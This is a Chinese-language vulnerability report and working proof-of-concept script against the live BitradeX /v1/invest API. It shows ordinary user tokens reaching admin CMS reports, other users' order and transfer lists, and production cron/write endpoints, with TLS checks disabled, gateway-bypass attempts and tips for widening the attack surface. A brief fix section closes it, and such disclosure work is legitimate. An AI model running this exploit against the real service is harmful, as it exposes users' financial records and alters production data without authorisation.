# BitradeX /v1/invest —— CMS 管理台报表 + 运维 void 任务「缺失管理角色校验」

## 0. 一句话结论
`/v1/invest` 的 `/CMS/**`（运营后台数据报表）与 `/cronjob/**`、`/fundpool/**`、`/product/add*`（运维/写型）只校验**登录态**，
不校验**管理角色/内部来源**。任意 `accountLevel=1` 普通用户 token 直接 `code:0`；无 token 一律 401。

## 1. 前置条件（缺一即假阴性）
1. 一条任意普通用户未过期 accessToken（JWT `accountLevel=1`），**且该用户智投已开通**：
   `GET /v1/invest/account/info` → `code:0`；未开通返回 `{"code":800000,"msg":"INVEST_NOT_OPEN"}`，此时换号。
2. 请求头必须三件：`Authorization: Bearer <t>`、`token: <同一 t>`、`check_agent: app_traffic`、`device: app`
   （建议再带 `lang: en`、`User-Agent: okhttp/4.9.3`）。
3. **不要带** `user-id` / `account-id` / `tenant-id` —— 网关见到即回 `{"code":499,"msg":"Illegal request."}`（98B）。
4. 必须直连：本机有系统/记录代理时 `curl --noproxy '*'`、`requests trust_env=False`、`urllib ProxyHandler({})`，
   否则回包会被中间层改写，全是假阴性。

## 2. 复现脚本
```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
BitradeX /v1/invest —— CMS 管理台报表 + 运维 void 任务「缺失管理角色校验」复现脚本

用法:
  TOK=<任意普通用户 accessToken> python bitradex_invest_cms_probe.py        # 只读（CMS 报表 + 无 token 对照）
  TOK=<...> python bitradex_invest_cms_probe.py --go                        # 追加触发写型/运维端点

前置:
  1) accountLevel=1 的普通用户 token，且该用户智投账户已开通
     （GET /v1/invest/account/info -> code 0；未开通返回 800000 INVEST_NOT_OPEN）
  2) 头必须: Authorization: Bearer <t> / token: <t> / check_agent: app_traffic / device: app
     不要带 user-id / account-id / tenant-id（网关 499 Illegal request）
  3) 直连: 本脚本不读系统代理；curl 用 --noproxy '*'
"""
import json
import os
import ssl
import sys
import urllib.error
import urllib.request

BASE = os.environ.get("BASE", "https://app.bitradex.ai").rstrip("/")
TOK = os.environ.get("TOK", "").strip()
GO = "--go" in sys.argv
# 任意他人 uid：用来证明 userId 参数不受「调用者=目标」约束（生产空库时为 total 0，属正常）
OTHER_UID = os.environ.get("OTHER_UID", "<任意他人uid>")

CTX = ssl.create_default_context()
CTX.check_hostname = False
CTX.verify_mode = ssl.CERT_NONE


def headers(tok, json_body=False):
    h = {
        "Accept": "application/json",
        "User-Agent": "okhttp/4.9.3",
        "check_agent": "app_traffic",
        "device": "app",
        "lang": "en",
    }
    if tok:
        h["Authorization"] = "Bearer " + tok
        h["token"] = tok
    if json_body:
        h["Content-Type"] = "application/json"
    return h


def call(method, path, tok, body=None, tag=""):
    data = json.dumps(body).encode() if body is not None else None
    req = urllib.request.Request(BASE + path, data=data,
                                 headers=headers(tok, data is not None), method=method)
    try:
        r = urllib.request.urlopen(req, timeout=20, context=CTX)
        st, txt = r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        st, txt = e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        st, txt = -1, repr(e)
    print("[%-34s] %-4s %-78s -> %s | %s"
          % (tag, method, path, st, txt.replace("\n", " ")[:260]), flush=True)
    return st, txt


if not TOK:
    sys.exit("缺少 TOK 环境变量（任意普通用户 accessToken）")

# 0) 对照：无 token 必 401 —— 证明是「校验了登录、没校验角色」，不是接口公开
call("GET", "/v1/invest/CMS/orderList?userId=%s&pageSize=2" % OTHER_UID, "", tag="control_no_token")

# 1) 智投开通状态（800000 = 该 token 未开通智投，换号）
call("GET", "/v1/invest/account/info", TOK, tag="invest_account_info")

# 2) CMS 运营看板（管理台数据，普通用户 code:0）
call("GET", "/v1/invest/CMS/operationDashboardData_AiRank", TOK, tag="cms_dash_ai_rank")
call("GET", "/v1/invest/CMS/operationDashboardData_UserRate?lang=cn", TOK, tag="cms_dash_user_rate")

# 3) CMS 报表 + 任意 userId（不受属主约束）
call("GET", "/v1/invest/CMS/orderList?userId=%s&pageSize=2" % OTHER_UID, TOK, tag="cms_order_list_other_uid")
call("GET", "/v1/invest/CMS/transferList?userId=%s&pageSize=3" % OTHER_UID, TOK, tag="cms_transfer_list_other_uid")

if not GO:
    print("dry-run：只跑了只读部分；确认授权后加 --go 再触发运维/写型端点")
    sys.exit(0)

# 4) 写型/运维端点：幂等、副作用最小，首选探针
call("POST", "/v1/invest/product/addfutureconfig", TOK, body={}, tag="product_addfutureconfig")

# 5) 定时任务 void 方法：200 + 0 字节 = 已执行（无回显，别当失败）
call("GET", "/v1/invest/cronjob/product_order_initializer/generateTodayData", TOK, tag="cron_generateTodayData")
call("GET", "/v1/invest/fundpool/init", TOK, tag="fundpool_init")
call("POST", "/v1/invest/cronjob/update-user-statistics/update-order-num-by-real", TOK, body={}, tag="cron_update_order_num")

# 6) 边界对照：内部面被网关关键词过滤（499），不是角色校验
call("POST", "/v1/invest/internal/orders/getOrderListByAllUser?uids=%s&pageSize=5" % OTHER_UID, TOK,
     body={}, tag="internal_block_499")
```

## 3. 判据表
| 端点 | 方法 | 期望回显 | 判定 |
|---|---|---|---|
| `/v1/invest/CMS/operationDashboardData_AiRank` | GET | `200 {"code":0,"data":{"allOrder":0,"onOrder":0,"cumulativeNum":"0","onNum":"0","rankOrder":[]},"msg":"Success."}` | 普通用户读运营看板成立 |
| `/v1/invest/CMS/operationDashboardData_UserRate` | GET | `200 code:0` | 同上 |
| `/v1/invest/CMS/orderList?userId=<任意uid>&pageSize=2` | GET | `200 {"code":0,"data":{"total":0,...,"records":[],"orders":[]}}` | userId 参数被接受、无属主校验（空库时 records 为空属正常） |
| `/v1/invest/CMS/transferList?userId=<任意uid>&pageSize=3` | GET | `200 code:0` | 同上（资金流水报表） |
| `/v1/invest/product/addfutureconfig` `{}` | POST | `200 {"code":0,"data":{},"msg":"Success."}` | 写型运维接口放行，幂等可重复 |
| `/v1/invest/cronjob/product_order_initializer/generateTodayData` | GET | `200`、**0 字节** | void 方法已执行（无回显不等于失败） |
| `/v1/invest/fundpool/init` | GET | `200`、**0 字节** | 同上 |
| `/v1/invest/cronjob/update-user-statistics/update-order-num-by-real` | POST | `200`、0 字节 | 同上 |
| 同一 CMS 路径**不带** Authorization | GET | `200 {"code":401,"msg":"Login expired, please retry","msgInfo":{"template":"Token expire."}}` | 关键对照：有登录校验、无角色校验 |
| `/v1/invest/internal/**` | any | `{"code":499,"msg":"Illegal request."}` 98B | 网关关键词过滤，与角色无关；`%69nternal`/`Internal`/`//internal`/`internal%2F` 均无效 |

**成立条件**：带普通 token 得 `code:0`，不带 token 得 401 —— 两者同时出现才说明是服务侧**角色校验缺失**。

## 4. 影响边界（如实写，别夸大）
- 生产智投数据为空：运营看板 `allOrder=0`、`fundamount=0`、edge-pool `total=0`，orderList/transferList `totalCount=0`，
  本轮**未取到任何跨用户订单/流水**。可达影响收敛为「管理台功能可被任意已登录用户调用」+「集成度/完整性风险」。
- 写型批处理（`add-order-profit` 等）会为全量用户生成日收益订单：**只打一次**，切勿循环重试（受理后常见 25s 读超时）。
- 同族 test 环境 `app.bitradex-test.com` 的同一 `/v1/invest/CMS/orderList?pageSize=10000` 在历史 POC 记录中一次回
  10,000 条跨 2,357 个 userId 的真实订单（含内部员工邮箱），说明**该接口一旦有数据即为全站订单读取面**——
  换环境复测时优先同时打 prod 与 test 两个 host。
- `/v1/invest/v3/api-docs` 对普通用户开放（131 paths，含 `/internal/balance/nodeBalanceIn|nodeBalanceOut`、
  `/internal/income-pool/*` 的 userId+amount 契约），可用于扩展攻击面，但内部写面当前被网关 499 拦死。

## 5. 常见失败原因（假阴性排查）
| 现象 | 原因 |
|---|---|
| `401 Login expired, please retry` | token 过期 / 未带 `Authorization` / 伪造 RS256 签名 |
| `{"code":499,"msg":"Illegal request."}` | 多带了 `user-id`/`account-id`/`tenant-id`，或路径命中 `internal` 关键词，或 `%2F`/大小写编码变体 |
| `{"code":800000,"msg":"INVEST_NOT_OPEN"}` | 该用户未开通智投，换一个已开通的普通号 |
| 200 但 0 字节 | 不是失败：`generateTodayData`/`fundpool/init` 是 void 方法，无响应体即已执行 |
| 全部超时/证书错误 | 本机代理拦截，改直连（`--noproxy '*'` / `trust_env=False`） |
| `404 Not Found` | 路径拼错；`/v1/invest` 前缀不可省，且 prod 与 test 域名后端不同 |

## 6. 修复视角
- `/CMS/**`、`/cronjob/**`、`/fundpool/**`、`/product/add*`、`/edge-pool/**` 必须加**管理员角色/内部来源**校验，不能只判登录态。
- 网关对 `/internal/**` 的 499 过滤需补大小写与编码归一化（防 `%69nternal` 类绕过）。
- 不要把服务 OpenAPI（`/v1/invest/v3/api-docs`）暴露在公网 App 网关。
